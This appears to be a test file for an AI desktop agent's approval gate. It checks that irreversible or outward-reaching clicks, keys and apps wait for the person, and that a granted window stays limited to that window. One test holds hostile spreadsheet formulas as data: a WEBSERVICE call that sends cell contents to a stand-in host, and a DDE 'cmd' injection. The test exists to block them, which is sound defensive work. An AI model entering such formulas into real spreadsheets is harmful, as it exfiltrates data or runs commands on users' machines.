"""D231: one window, handed over by a click. What passes without a question, and what never does."""

import json
from dataclasses import replace

import pytest
from desktop_fakes import OWN_PID, FakeDesktop, demo_nodes
from test_desktop import desktop, element, observe, run
from test_shell_core import Harness, ScriptedModel, action

from zoro.desktop.backend import DesktopError
from zoro.desktop.hand import Hand, is_final, reaches_out
from zoro.persona.settings import Companion
from zoro.policy.approvals import PendingApproval
from zoro.policy.risk import ActionRisk
from zoro.task.permission import FULL_LIMIT_S, Mode, TaskPermission
from zoro.tools.base import ApprovalDisplay, ToolCall, ToolError

FINAL = """
Send|Send now|Submit|Post|Publish…|Share|Reply|Forward|Upload|Delete|Delete slide|Remove
Discard changes|Don't save|Don’t save|_Delete|De&lete|Empty trash|Reset|Overwrite|Replace all
Buy now|Pay|Order|Checkout|Transfer|Sign in|Log out|Allow|Grant access|Accept|I agree|Confirm
Install|Uninstall|Update now|Enable macros|Run|Print…|Close|Quit|Settings|OK, delete it
Löschen|Senden|Envoyer|Supprimer|Eliminar|Comprar|Elimina|Excluir|送信|Удалить||  |1
Unsubscribe|Move to Trash|Purchase|Call|Invite people|Empty|Save and close
Yes|OK|_OK|Continue|Next|Proceed|Done|Apply|Replace"""
ORDINARY = """
Bold|New slide|Insert|Title|Font size|Undo|Redo|Save|Slide 3|Heading 1|Layout|Text box|Centre
Add row|Copy|Paste|Table|Picture|Zoom in|Green|Postpone|Orderly list|Next slide|Start value"""


@pytest.mark.parametrize("name", FINAL[1:].replace("\n", "|").split("|"))
def test_what_cannot_be_taken_back_waits_for_the_person(name):
    assert is_final("invoke", name), name


@pytest.mark.parametrize("name", ORDINARY[1:].replace("\n", "|").split("|"))
def test_ordinary_work_goes_on(name):
    assert not is_final("invoke", name), name


def test_keys_and_words():
    for keys in ("{CTRL+ENTER}", "{CTRL+W}", "{CTRL+P}", "{CTRL+O}", "{F8}", "{ALT+F4}", "{NO}"):
        assert is_final("send_keys", "Body", keys), keys
    for keys in ("{CTRL+S}", "{CTRL+B}", "{TAB}", "Hello {ENTER} world", "{CTRL+Z}", "{DELETE}"):
        assert not is_final("send_keys", "Body", keys), keys
    # Enter in a small field answers the dialog around it; Space or Enter on a button presses it.
    assert is_final("send_keys", "File name", "a.txt{ENTER}", role="edit", height=30)
    assert not is_final("send_keys", "File name", "my notes", role="edit", height=30)
    assert is_final("send_keys", "Delete", "{SPACE}", role="button")
    assert not is_final("send_keys", "Bold", "{SPACE}", role="button")
    assert is_final("send_keys", "Photo 3", "{DELETE}", role="listitem")
    assert not is_final("set_text", "Send to", "Anna")
    assert is_final("click_at", "Bold") and is_final("anything new", "Bold")


def test_a_formula_cannot_carry_the_table_away():
    for text in ('=WEBSERVICE("http://x.example/"&A1)', "=cmd|' /C calc'!A0", '=HYPERLINK("x")'):
        assert is_final("set_text", "A2", text) and is_final("send_keys", "A2", text), text
    assert not is_final("set_text", "A2", "=SUM(A1:A9)")


def test_apps_that_reach_other_people_are_never_left_alone():
    for name in (
        "firefox",
        "chrome.exe",
        "Chromium",
        "org.mozilla.thunderbird",
        "Alacritty",
        "slack",
    ):
        assert reaches_out(name), name
    for name in (
        "explorer.exe",
        "org.gnome.Nautilus",
        "cmd.exe",
        "foot",
        "ghostty",
        "signal-desktop",
        "",
    ):
        assert reaches_out(name), name
    for name in (
        "soffice.bin",
        "gimp-2.10",
        "org.gnome.TextEditor",
        "winword.exe",
        "blender",
        "krita",
    ):
        assert not reaches_out(name), name


def pending(tool, touches=None, risk=ActionRisk.EXTERNAL_WRITE):
    display = ApprovalDisplay(fields=(), consequence="c", touches=touches)
    return PendingApproval(call=ToolCall(name=tool, arguments={}), risk=risk, display=display)


def test_away_covers_only_the_window_that_was_handed_over():
    now = [0.0]
    away = TaskPermission(Mode.AWAY, window=900, clock=lambda: now[0])
    assert away.covers(pending("desktop.invoke", (900, False)))
    assert not away.covers(pending("desktop.invoke", (900, True)))
    assert not away.covers(pending("desktop.invoke", (901, False)))
    assert not away.covers(pending("desktop.invoke"))
    for other in ("desktop.click_at", "desktop.launch_app", "browser.click", "shell.run"):
        assert not away.covers(pending(other, (900, False))), other
    now[0] = FULL_LIMIT_S + 1
    assert not away.covers(pending("desktop.invoke", (900, False)))


def test_away_without_a_window_is_ask():
    assert TaskPermission(Mode.AWAY).mode is Mode.ASK
    for mode in (Mode.ASK, Mode.AUTOPILOT, Mode.FULL):
        quiet = TaskPermission(mode, window=900)
        assert not quiet.covers(pending("desktop.invoke", (900, False))), mode


async def test_the_tools_say_themselves_what_they_touch():
    fake = FakeDesktop()
    fake.trees[10] = [replace(n, name="Send") if n.name == "Buy now" else n for n in demo_nodes()]
    async with desktop(fake) as (_, registry, _):
        listed = await run(registry, "desktop.list_windows")
        seen = await observe(registry, window_id=listed["windows"][0]["id"])

        def touches(name, tool="desktop.invoke", **more):
            args = {"element_id": element(seen, name)["id"], **more}
            return registry.prepare(ToolCall(name=tool, arguments=args)).approval_display.touches

        assert touches("Add one") == (900, False)
        assert touches("Send") == (900, True)
        assert touches("Name", "desktop.set_text", text="Anna") == (900, False)


@pytest.mark.parametrize(
    ("mode", "ran", "asks"), [("away", 2, False), ("asking", 4, True), ("elsewhere", 4, True)]
)
async def test_while_away_the_steps_before_send_are_done_and_send_waits(mode, ran, asks):
    """One package with "Send" in it must not make the whole work wait for the person."""
    fake = FakeDesktop()
    fake.trees[10] = [replace(n, name="Send") if n.name == "Buy now" else n for n in demo_nodes()]
    async with desktop(fake) as (controller, registry, _):
        hand = await controller.front()
        controller.hand_over(
            replace(hand, pid=901) if mode == "elsewhere" else hand, away=mode != "asking"
        )
        seen = await observe(registry, window_id=hand.window_id)
        name, add, send = (element(seen, n)["id"] for n in ("Name", "Add one", "Send"))
        steps = [
            {"action": "set_text", "element_id": name, "text": "Anna"},
            {"action": "invoke", "element_id": add},
            {"action": "invoke", "element_id": send},
            {"action": "invoke", "element_id": add},
        ]
        call = ToolCall(name="desktop.steps", arguments={"steps": steps})
        ready = registry.prepare(call)
        assert ready.approval_display.touches == (900, asks)
        assert dict(ready.approval_display.fields)["Steps"] == str(ran)
        assert ("Send" in str(ready.approval_display.details)) is asks
        if mode == "away":
            done = (await ready.execute()).model_dump()
            assert (done["done"], done["ran"], done["of"]) == (False, 2, 4)
            assert "Step 3" in done["stopped"] and "waits for the person" in done["stopped"]
            alone = {"steps": [steps[2]]}
            again = await observe(registry, window_id=hand.window_id)
            alone["steps"][0]["element_id"] = element(again, "Send")["id"]
            last = registry.prepare(ToolCall(name="desktop.steps", arguments=alone))
            assert last.approval_display.touches == (900, True)  # This one asks.
            controller.take_back()
            assert controller.away is False


async def test_a_click_lends_one_app_and_the_end_takes_it_back():
    async with desktop(allow={"apps": []}) as (controller, registry, _):
        hand = await controller.front()
        assert (hand.pid, hand.process, hand.title) == (900, "desktopapp.exe", "Zoro desktop test")
        with pytest.raises(ToolError):
            await observe(registry, window_id=hand.window_id)
        controller.hand_over(hand)
        await observe(registry, window_id=hand.window_id)
        listed = await registry.prepare(
            ToolCall(name="desktop.list_windows", arguments={})
        ).execute()
        allowed = [w["process"] for w in listed.model_dump()["windows"] if w["allowed"]]
        assert allowed == ["desktopapp.exe"]
        controller.take_back()
        with pytest.raises(ToolError):
            await observe(registry, window_id=hand.window_id)
        with pytest.raises(DesktopError):
            controller.hand_over(Hand("w99", 900, "desktopapp.exe", "made up"))


async def test_zoro_itself_and_protected_windows_cannot_be_handed_over():
    fake = FakeDesktop(foreground_hwnd=13)  # Zoro's own window is in front: the next one counts.
    async with desktop(fake, allow={"apps": []}) as (controller, _, _):
        assert (await controller.front()).pid == 900
        fake.foreground_hwnd = 12  # Runs with more rights than Zoro.
        assert await controller.front() is None
        fake.windows_list = [w for w in fake.windows_list if w.pid == OWN_PID]
        fake.foreground_hwnd = 13
        assert await controller.front() is None


# The widget as the core sees it.


class FakeChild:
    def __init__(self, heard):
        self.heard, self.lines, self.closed = heard, [], False

    def send(self, line):
        self.lines.append(json.loads(line))

    def close(self):
        self.closed = True


class FakeVoice:
    def __init__(self):
        self.mic, self.final, self.asked = "off", None, []

    def view(self):
        return {
            "available": True, "mic": self.mic, "notice": None, "decoding": False, "muted": False,
            "speaking": False, "partial": "", "final": dict(self.final) if self.final else None,
            "wake": False, "wake_available": False, "level": 0.0, "speech": None,
        }  # fmt: skip

    def talk(self):
        self.asked.append("talk")

    def discard(self):
        self.asked.append("discard")

    def __getattr__(self, name):
        return lambda *a, **k: None


async def widget(tmp_path, setting="on", voice=None, **options):
    h = Harness(
        tmp_path,
        ScriptedModel(action("write", text="x"), {"kind": "finish", "result": "done"}),
        voice=voice,
        companion=Companion(widget=setting, onboarded=True),
    )
    children = []
    h.core.pet.start = lambda heard: children.append(FakeChild(heard)) or children[-1]
    h.core.pet.place_file = tmp_path / "widget.json"
    await h.start()
    return h, children


async def stop(h):
    h.core.quit()
    await h.serving


async def test_the_widget_is_there_only_when_the_person_wants_it(tmp_path):
    h, children = await widget(tmp_path, "ask")
    assert not children and h.view()["pet"]["available"] and not h.view()["pet"]["on"]
    h.core.settings({"widget": "on"})
    assert len(children) == 1 and h.view()["pet"]["on"]
    children[0].heard({"do": "off"})
    await h.until(lambda: children[0].closed)
    assert h.core.companion.widget == "off"
    h.core.settings({"widget": "on"})
    await stop(h)
    assert children[1].closed


async def test_a_task_from_the_widget_asks_in_the_window(tmp_path):
    h, (child,) = await widget(tmp_path)
    child.heard({"do": "go", "text": "Make the note", "away": True})  # No window: it must ask.
    await h.pending()
    assert child.lines[-1]["state"] == "waiting" and "approval" not in json.dumps(child.lines[-1])
    assert not h.effects and not h.core._state.away
    for lie in ("approve", "yes", "allow", "resume", "quit"):
        child.heard({"do": lie, "text": "yes", "away": True})
    child.heard({"do": "go", "text": ["no"], "away": 1})
    child.heard({"do": "open"})
    await h.until(lambda: "show" in str(h.ui.__dict__))
    assert h.core._pending is not None and not h.effects
    child.heard({"do": "stop"})
    await h.finished()
    assert not h.effects
    await stop(h)


async def test_what_is_said_to_the_widget_is_not_sent_twice(tmp_path):
    voice = FakeVoice()
    h, (child,) = await widget(tmp_path, voice=voice)
    h.core.refresh()
    child.heard({"do": "talk"})
    await h.until(lambda: voice.asked == ["talk"])
    voice.mic = "listening"
    h.core.refresh()
    assert child.lines[-1]["state"] == "listening"
    voice.mic, voice.final = "off", {"id": 1, "text": "Open notes", "confident": True, "cut": False}
    h.core.refresh()
    assert child.lines[-1]["final"] == {"id": 1, "text": "Open notes", "confident": True}
    assert h.view()["voice"]["final"]["elsewhere"] is True
    h.core.pet.window_hidden = lambda: False  # Now to the window.
    assert not h.core.pet.takes_talk()
    voice.final = {**voice.final, "id": 2}
    h.core.refresh()
    assert h.view()["voice"]["final"]["elsewhere"] is False
    h.core.pet.window_hidden = lambda: True
    assert h.core.pet.takes_talk()
    await stop(h)


async def test_a_widget_that_dies_is_not_started_for_ever(tmp_path):
    h, children = await widget(tmp_path)
    children[0].heard({"do": "ended"})
    await h.until(lambda: not h.view()["pet"]["available"])
    h.core.settings({"name": "Kit"})
    assert len(children) == 1
    h.core.settings({"widget": "on"})
    assert len(children) == 2
    await stop(h)


@pytest.mark.parametrize("end", ["done", "stopped", "broken"])
async def test_every_end_of_the_task_takes_the_window_back(tmp_path, end):
    async with desktop(allow={"apps": []}) as (controller, _, _):
        h, _ = await widget(tmp_path)
        h.session.desktop = controller
        if end == "broken":
            h.core.memory.seed = None  # An error of Zoro's own, before the model is asked.
        h.core.submit("Make the note", hand=await controller.front())
        assert controller.hand is not None and controller.allow.allows("desktopapp.exe")
        if end != "broken":
            card = await h.pending()
            assert controller.hand is not None  # It lasts as long as the task.
            if end == "stopped":
                h.core.cancel()
            else:
                h.core.approve(card["call_id"])
        await h.finished()
        assert controller.hand is None and not controller.allow.allows("desktopapp.exe")
        h.session.desktop = None
        await stop(h)


async def test_a_task_from_the_window_never_inherits_a_window(tmp_path):
    async with desktop(allow={"apps": []}) as (controller, _, _):
        h, _ = await widget(tmp_path)
        h.session.desktop = controller
        controller.hand_over(await controller.front())
        h.core.submit("Make the note")
        assert controller.hand is None and h.core._state.window is None
        await h.pending()
        h.core.cancel()
        await h.finished()
        h.session.desktop = None
        await stop(h)


async def test_a_desktop_without_a_place_above_the_windows_ends_it(tmp_path):
    h, (child,) = await widget(tmp_path)
    child.heard({"do": "ready", "layer": False})
    await h.until(lambda: child.closed and not h.view()["pet"]["available"])
    assert "stay above" in h.view()["toast"]["text"]
    await stop(h)


async def test_the_widget_says_why_a_request_did_not_start_and_is_quiet_beside_the_window(tmp_path):
    h, (child,) = await widget(tmp_path)
    h.core.pet.window_hidden = lambda: False
    h.core._switching = object()  # Any reason to refuse will do.
    child.heard({"do": "go", "text": "Make the note", "away": False})
    await h.until(lambda: child.lines[-1]["state"] == "error")
    assert "Model switch in progress" in child.lines[-1]["line"] and child.lines[-1]["quiet"]
    h.core.pet.window_hidden, h.core._switching = lambda: True, None
    h.core.window_changed()
    await h.until(lambda: not child.lines[-1]["quiet"])
    await stop(h)


async def test_it_stays_where_it_was_put(tmp_path):
    h, (child,) = await widget(tmp_path)
    child.heard({"do": "moved", "right": 300, "bottom": 40})
    child.heard({"do": "moved", "right": -5, "bottom": "x"})
    child.heard({"do": "here"})
    await h.until(lambda: child.lines[-1]["at"] == [300, 40])
    await stop(h)


@pytest.mark.parametrize(
    "name",
    "Extension Manager...|Add-ons|Open Remote|Open Location|Mail Merge|Commit|Clear|Encrypt|"
    "Digital Signatures|Enable Editing|Console|Python-Fu|Restore Defaults|Reject All|Block".split(
        "|"
    ),
)
def test_names_that_reach_further_than_the_document_ask(name):
    assert is_final("invoke", name)


@pytest.mark.parametrize(
    "name", "Bold|New Slide|Clear Formatting|Merge Cells|Export|Save".split("|")
)
def test_ordinary_work_in_a_document_goes_on(name):
    assert not is_final("invoke", name)
